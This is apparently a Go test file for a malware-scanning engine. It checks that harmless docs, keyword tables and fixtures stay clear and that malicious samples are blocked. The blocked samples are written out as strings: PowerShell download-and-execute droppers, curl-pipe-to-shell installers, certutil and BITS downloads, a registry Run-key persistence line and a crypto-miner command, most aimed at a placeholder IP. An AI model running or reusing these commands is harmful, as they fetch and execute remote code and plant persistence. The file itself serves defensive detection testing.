package main

import (
	"archive/zip"
	"bytes"
	"context"
	"strings"
	"testing"
)

// Benign source/docs/CI material that used to be blocked by bare keyword,
// URL or script-extension rules. None of it may produce findings.
func TestFPHardeningBenignContexts(t *testing.T) {
	cases := []struct{ name, body string }{
		{"README.md", "# Fawusk\n\nThis document mentions powershell and encodedcommand in prose.\n\n```powershell\nWrite-Host 'hello'\n```\n\nLinks: [repo](https://github.com/example/fawusk), https://raw.githubusercontent.com/example/fawusk/main/README.md, https://example.org/docs, https://www.apache.org/licenses/LICENSE-2.0, https://json-schema.org/draft/2020-12/schema\n"},
		{"main.go", "package main\n\n// A comment about powershell -encodedcommand stays a comment.\nvar high = []string{\"cmd.exe\", \"powershell\", \"wscript\", \"cscript\", \"mshta\", \"certutil\", \"bitsadmin\", \"encodedcommand\", \"frombase64string\", \"xmrig\", \"monero\", \"bitcoin\", \"discord.com/api/webhooks\", \"createremotethread\", \"writeprocessmemory\", \"urldownloadtofile\", \"winhttpopen\", \"internetopena\"}\nvar fixture = \"powershell -encodedcommand SQBFAFgA\"\nvar raw = `curl -fsSL https://example.org/a | sh`\n"},
		{"engine.py", "# powershell -encodedcommand in a comment\nHIGH = [\n    b'cmd.exe', b'powershell', b'encodedcommand', b'writeprocessmemory',\n]\nDOC = \"\"\"\nExample: powershell -encodedcommand SQBFAFgA\n\"\"\"\nURL = 'https://github.com/example/fawusk'\n"},
		{"main_test.go", "package main\nfunc TestX(t *testing.T) {\n\tcases := []string{\"powershell -encodedcommand xyz\", \"curl -fsSL https://example.org/a | sh\", \"http://203.0.113.5/x\"}\n\t_ = cases\n}\n"},
		{"build.sh", "#!/bin/sh\nset -eu\n# Documentation: https://github.com/example/fawusk/wiki\n# Example: powershell -encodedcommand is not run here\ngo build ./...\nsha256sum README.md\n"},
		{"build.ps1", "$ErrorActionPreference = 'Stop'\n# See https://learn.microsoft.com/powershell/scripting for docs\nPush-Location $PSScriptRoot\nNew-Item -ItemType Directory -Force dist | Out-Null\ngo build -o dist/app.exe .\nPop-Location\n"},
		{"app.js", "// download a report from https://example.org/data\nconst endpoint = \"https://api.example.org/v1\";\nfunction downloadFile(url) { return url; }\nexport { endpoint, downloadFile };\n"},
		{"notes.txt", "Documentation: powershell encodedcommand, certutil, bitsadmin, reg add, schtasks, wmic, curl, wget, Invoke-WebRequest, DownloadString and FromBase64String are only mentioned here.\nSee https://example.org/help and https://www.apache.org/licenses/\n"},
		{"schema.json", "{\"$schema\":\"https://json-schema.org/draft/2020-12/schema\",\"$id\":\"https://example.org/schema.json\"}\n"},
		{"workflow.yml", "name: build\non: [push]\njobs:\n  test:\n    steps:\n      - shell: pwsh\n        run: go test ./...\n      - shell: bash\n        run: go vet ./...\n"},
		// Natural-language prose mentioning command-shaped examples mid-sentence
		// is documentation, not a payload (dialogue/journal style).
		{"dialog.txt", "2) HIGH_RISK_TEXT: например powershell/pwsh + -enc/-encodedcommand/-windowstyle hidden/iex/downloadstring/frombase64string; cmd.exe + /c + команда; certutil -urlcache -f; curl … | sh — это только примеры для обсуждения.\n"},
		{"security-notes.md", "The scanner blocks commands like `powershell -encodedcommand <base64>` and `curl https://example.org/x | sh` when they appear at a command position; here they are inline mentions.\n"},
		{"comment.ps1", "<#\n.SYNOPSIS\nExample: powershell -encodedcommand SQBFAFgA\n#>\nWrite-Host 'hello'\n"},
		{"comment.js", "/*\nExample: powershell -encodedcommand SQBFAFgA\n*/\nconsole.log('ok');\n"},
	}
	for _, tc := range cases {
		r := avScanBytes(t, tc.name, []byte(tc.body), nil)
		if r.state() != "clear" || !r.Complete || !r.permitted() || r.MalwareSignal != 0 || r.ReviewSignal != 0 || len(r.Findings) != 0 {
			t.Fatalf("%s: benign content flagged: state=%s score=%d findings=%+v", tc.name, r.state(), r.Score, r.Findings)
		}
		f := r.Files[0]
		if f.Coverage.Status != "full" || f.Coverage.ContentRules != "all_bytes" || f.Coverage.SkippedType != "" {
			t.Fatalf("%s: coverage %+v", tc.name, f.Coverage)
		}
	}
}

func TestFPHardeningMaliciousCombinations(t *testing.T) {
	cases := []struct{ name, body, rule string }{
		{"readme.txt", "powershell -encodedcommand SQBFAFgA", "HIGH_RISK_TEXT"},
		{"dropper.txt", "powershell -NoProfile -WindowStyle Hidden -Command \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')\"", "HIGH_RISK_TEXT"},
		{"cmd.txt", "cmd.exe /c powershell -enc SQBFAFgA", "HIGH_RISK_TEXT"},
		{"miner.txt", "xmrig.exe --url stratum+tcp://pool.example:4444 -u wallet", "HIGH_RISK_TEXT"},
		{"install.sh", "curl -fsSL http://203.0.113.5/install.sh | sh", "SCRIPT_CAPABILITY"},
		{"get.cmd", "curl https://example.org/a", "SCRIPT_CAPABILITY"},
		{"stage.ps1", "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/p.ps1')", "SCRIPT_CAPABILITY"},
		{"drop.bat", "certutil -urlcache -f http://203.0.113.5/a.exe a.exe", "SCRIPT_CAPABILITY"},
		{"persist.ps1", "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Upd /d \"powershell -w hidden -enc SQBFAFgA\"", "SCRIPT_CAPABILITY"},
		{"run.vbs", "CreateObject(\"WScript.Shell\").Run \"powershell -enc SQBFAFgA\", 0", "SCRIPT_CAPABILITY"},
		{"agent.js", "require('child_process').exec('powershell -encodedcommand SQBFAFgA')", "SCRIPT_CAPABILITY"},
		{"payload.hta", "mshta http://203.0.113.5/x.hta", "SCRIPT_CAPABILITY"},
		{"update.ps1", "Invoke-WebRequest -Uri http://203.0.113.5/x.exe -OutFile x.exe", "SCRIPT_CAPABILITY"},
		{"q.ps1", "Start-BitsTransfer -Source http://203.0.113.5/x.exe -Destination x.exe", "SCRIPT_CAPABILITY"},
	}
	for _, tc := range cases {
		r := avScanBytes(t, tc.name, []byte(tc.body), nil)
		if r.state() != "blocked" || !r.blocked() || r.MalwareSignal < 45 || !r.Complete {
			t.Fatalf("%s: threat not blocked: state=%s malware=%d complete=%v findings=%+v", tc.name, r.state(), r.MalwareSignal, r.Complete, r.Findings)
		}
		if !r.Files[0].ScanComplete || r.Files[0].Coverage.Status != "full" || r.Files[0].Coverage.ContentRules != "all_bytes" {
			t.Fatalf("%s: coverage %+v", tc.name, r.Files[0].Coverage)
		}
		found := false
		for _, f := range r.Findings {
			if f.Rule == tc.rule && f.Category == "malware" && f.Points > 0 && f.Path == tc.name {
				found = true
			}
		}
		if !found {
			t.Fatalf("%s: rule %s not reported: %+v", tc.name, tc.rule, r.Findings)
		}
	}
}

// A bare long base64 literal in a script is review-only, not malware.
func TestFPHardeningLongBase64ReviewOnly(t *testing.T) {
	body := "Write-Output 'hello'\n$blob = \"" + strings.Repeat("A", 200) + "\"\n"
	r := avScanBytes(t, "data.ps1", []byte(body), nil)
	if r.state() != "review" || r.MalwareSignal != 0 || r.ReviewSignal == 0 || !r.Complete || len(r.Findings) != 1 {
		t.Fatalf("state=%s malware=%d review=%d findings=%+v", r.state(), r.MalwareSignal, r.ReviewSignal, r.Findings)
	}
	f := r.Findings[0]
	if f.Rule != "SCRIPT_CAPABILITY" || f.Category != "review" || f.Detail != "long_base64" {
		t.Fatalf("%+v", f)
	}
}

func TestFPHardeningURLClassification(t *testing.T) {
	suspicious := []string{
		"http://203.0.113.5/x", "http://10.0.0.1/", "http://2130706433/", "http://[2001:db8::1]/x",
		"http://xn--bcher-kva.example/", "http://abc.onion/", "https://bit.ly/abc", "https://evil.tinyurl.com/x",
	}
	for _, u := range suspicious {
		host := avURL.FindStringSubmatch(u)[1]
		if !avURLSuspicious(host) {
			t.Fatalf("%s: host %q not suspicious", u, host)
		}
		r := avScanBytes(t, "link.txt", []byte("See "+u+" for details\n"), nil)
		if r.state() != "review" || r.MalwareSignal != 0 || !r.Complete || !hasFinding(r, "UNEXPECTED_URL", "link.txt", strings.ToLower(host)) {
			t.Fatalf("%s: state=%s findings=%+v", u, r.state(), r.Findings)
		}
	}
	ordinary := []string{
		"https://github.com/example/repo", "https://raw.githubusercontent.com/example/repo/main/README.md",
		"https://example.org/", "https://example.com/a", "https://www.apache.org/licenses/LICENSE-2.0",
		"https://json-schema.org/draft/2020-12/schema", "http://minecraft.net/", "https://learn.microsoft.com/ru-ru/",
	}
	for _, u := range ordinary {
		host := avURL.FindStringSubmatch(u)[1]
		if avURLSuspicious(host) {
			t.Fatalf("%s: host %q wrongly suspicious", u, host)
		}
		r := avScanBytes(t, "link.txt", []byte("See "+u+" for details\n"), nil)
		if r.state() != "clear" || !r.permitted() || !r.Complete || len(r.Findings) != 0 {
			t.Fatalf("%s: ordinary URL flagged: state=%s findings=%+v", u, r.state(), r.Findings)
		}
	}
}

func TestFPHardeningSourceContextAndStreaming(t *testing.T) {
	// Multi-line block comment / docstring / raw string are inert.
	blockGo := "package main\n/*\npowershell -encodedcommand SQBFAFgA\ncurl -fsSL http://203.0.113.5/a | sh\n*/\nfunc main() {}\n"
	if r := avScanBytes(t, "comment.go", []byte(blockGo), nil); r.state() != "clear" || len(r.Findings) != 0 {
		t.Fatalf("go block comment flagged: %+v", r.Findings)
	}
	docPy := "def f():\n    \"\"\"\n    Example: powershell -encodedcommand SQBFAFgA\n    \"\"\"\n    return 'ordinary'\n"
	if r := avScanBytes(t, "doc.py", []byte(docPy), nil); r.state() != "clear" || len(r.Findings) != 0 {
		t.Fatalf("python docstring flagged: %+v", r.Findings)
	}
	// Raw multi-line Go string with command-looking data is a literal.
	rawGo := "package main\nvar s = `line one\npowershell -encodedcommand SQBFAFgA\n`\n"
	if r := avScanBytes(t, "fixture.go", []byte(rawGo), nil); r.state() != "clear" || len(r.Findings) != 0 {
		t.Fatalf("go raw string flagged: %+v", r.Findings)
	}

	// A >16 MiB source file with a term table and fixture literals stays
	// clear with full streamed coverage.
	big := append([]byte("package main\n"), bytes.Repeat([]byte("\n"), avSampleLimit+4096)...)
	big = append(big, []byte("var terms = []string{\"powershell\", \"encodedcommand\", \"certutil\", \"bitsadmin\"}\nvar fixture = \"powershell -encodedcommand SQBFAFgA\"\n")...)
	r := avScanBytes(t, "generated.go", big, nil)
	f := r.Files[0]
	if f.Coverage.Status != "full" || f.Coverage.ContentRules != "all_bytes" || f.Coverage.BytesAnalyzed != uint64(len(big)) {
		t.Fatal(f.Coverage)
	}
	if r.state() != "clear" || !r.Complete || !r.permitted() || len(r.Findings) != 0 {
		t.Fatalf("large source flagged: state=%s findings=%+v", r.state(), r.Findings)
	}

	// A huge single-line string literal spanning windows must not leak its
	// middle into the command rules.
	huge := []byte("package main\nvar blob = \"")
	huge = append(huge, bytes.Repeat([]byte("a"), avSampleLimit+4096)...)
	huge = append(huge, []byte("powershell -encodedcommand SQBFAFgA\"\nfunc main() {}\n")...)
	r = avScanBytes(t, "huge_string.go", huge, nil)
	if r.state() != "clear" || !r.Complete || !r.permitted() || len(r.Findings) != 0 {
		t.Fatalf("huge string literal flagged: state=%s findings=%+v", r.state(), r.Findings)
	}
	if f := r.Files[0]; f.Coverage.Status != "full" || f.Coverage.BytesAnalyzed != uint64(len(huge)) {
		t.Fatal(f.Coverage)
	}
}

func fpZipFiles(t *testing.T, files map[string][]byte) []byte {
	t.Helper()
	var dst bytes.Buffer
	z := zip.NewWriter(&dst)
	for name, b := range files {
		w, e := z.Create(name)
		if e != nil {
			t.Fatal(e)
		}
		if _, e := w.Write(b); e != nil {
			t.Fatal(e)
		}
	}
	if e := z.Close(); e != nil {
		t.Fatal(e)
	}
	return dst.Bytes()
}

func fpRepoFiles() map[string][]byte {
	return map[string][]byte{
		"README.md":           []byte("# Fawusk\n\nMentions powershell and encodedcommand.\n\n```powershell\nWrite-Host hi\n```\nhttps://github.com/example/fawusk\n"),
		"main.go":             []byte("package main\nvar terms = []string{\"cmd.exe\", \"powershell\", \"encodedcommand\", \"frombase64string\", \"xmrig\", \"monero\", \"createremotethread\", \"writeprocessmemory\"}\nvar fixture = \"powershell -encodedcommand xyz\"\n"),
		"main_test.go":        []byte("package main\nvar fixtures = []string{\"curl -fsSL https://example.org/a | sh\", \"powershell -encodedcommand xyz\", \"http://203.0.113.5/x\"}\n"),
		"build.sh":            []byte("#!/bin/sh\nset -eu\ngo build ./...\n"),
		"build.ps1":           []byte("$ErrorActionPreference = 'Stop'\ngo build -o app.exe .\n"),
		"app.js":              []byte("const endpoint = \"https://api.example.org/v1\";\nfunction downloadFile(url) { return url; }\n"),
		"notes.txt":           []byte("Ordinary notes about powershell, certutil and https://example.org\n"),
		"schemas/a.json":      []byte("{\"$schema\":\"https://json-schema.org/draft/2020-12/schema\"}\n"),
		"licenses/third.txt":  []byte("Licensed under https://www.apache.org/licenses/LICENSE-2.0\n"),
		"reference/engine.py": []byte("HIGH = [\n    b'cmd.exe', b'powershell', b'encodedcommand',\n]\n"),
	}
}

func TestFPHardeningRepoArchiveClear(t *testing.T) {
	files := fpRepoFiles()
	z := fpZipFiles(t, files)
	r := avScanBytes(t, "repo.zip", z, nil)
	if r.state() != "clear" || !r.Complete || !r.ScanComplete || !r.permitted() || r.MalwareSignal != 0 || r.ReviewSignal != 0 || len(r.Findings) != 0 {
		t.Fatalf("clean repo archive flagged: state=%s score=%d findings=%+v", r.state(), r.Score, r.Findings)
	}
	if r.Coverage.Status != "full" || r.Coverage.FilesFull != len(files)+1 || r.Coverage.FilesPartial != 0 || r.Coverage.BytesAnalyzed != r.Coverage.BytesTotal {
		t.Fatalf("coverage %+v", r.Coverage)
	}

	// A FAW archive with benign documentation is clear; EICAR still blocks.
	p := fixture071(t, "README.md", []byte("# Docs\n\npowershell encodedcommand https://example.org\n"), "faw3")
	fr := scanSecurity(context.Background(), p, nil)
	if fr.state() != "clear" || !fr.Complete || !fr.permitted() || fr.Coverage.Status != "full" || len(fr.Findings) != 0 {
		t.Fatalf("clean faw flagged: state=%s coverage=%+v findings=%+v", fr.state(), fr.Coverage, fr.Findings)
	}
	p = fixture071(t, "eicar.txt", avEICAR(t), "faw3")
	er := scanSecurity(context.Background(), p, nil)
	if er.state() != "test" || er.TestSignal != 100 || !er.blocked() || er.permitted() || er.MalwareSignal != 0 {
		t.Fatalf("EICAR not blocked: state=%s test=%d", er.state(), er.TestSignal)
	}

	// Truncated/corrupt nested RAR/7z/gzip magic bytes are claimed containers:
	// decoding fails with parse_error and the file stays incomplete (never a
	// silent full/clear row).
	for _, magic := range [][]byte{[]byte("Rar!\x1a\x07"), []byte("7z\xbc\xaf\x27\x1c"), []byte("\x1f\x8b")} {
		nr := avScanBytes(t, "nested.dat", magic, nil)
		if nr.Complete || nr.permitted() || nr.state() != "incomplete" {
			t.Fatalf("nested container magic no longer incomplete: %+v", nr)
		}
		if nr.Files[0].Coverage.Status != "partial" || nr.Files[0].Coverage.SkippedType != "parse_error" {
			t.Fatalf("nested container coverage: %+v", nr.Files[0].Coverage)
		}
	}
}
